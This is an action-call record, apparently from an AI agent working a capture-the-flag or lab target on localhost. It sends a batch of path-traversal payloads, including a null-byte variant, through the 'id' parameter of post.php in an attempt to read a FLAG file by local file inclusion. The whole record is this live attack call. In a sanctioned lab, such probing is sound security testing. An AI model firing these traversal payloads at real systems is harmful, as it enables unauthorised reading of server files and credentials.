# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":5,"query":{"id":"{{list::row(../../../../../../FLAG.php|../../../../../FLAG.php|../../../../../../FLAG.php%00|../../../../../../flag|../../../../../../FLAG)}}"},"url":"http://127.0.0.1:32857/post.php"},"identifier":"lfi_read_flag_traversal"}
```

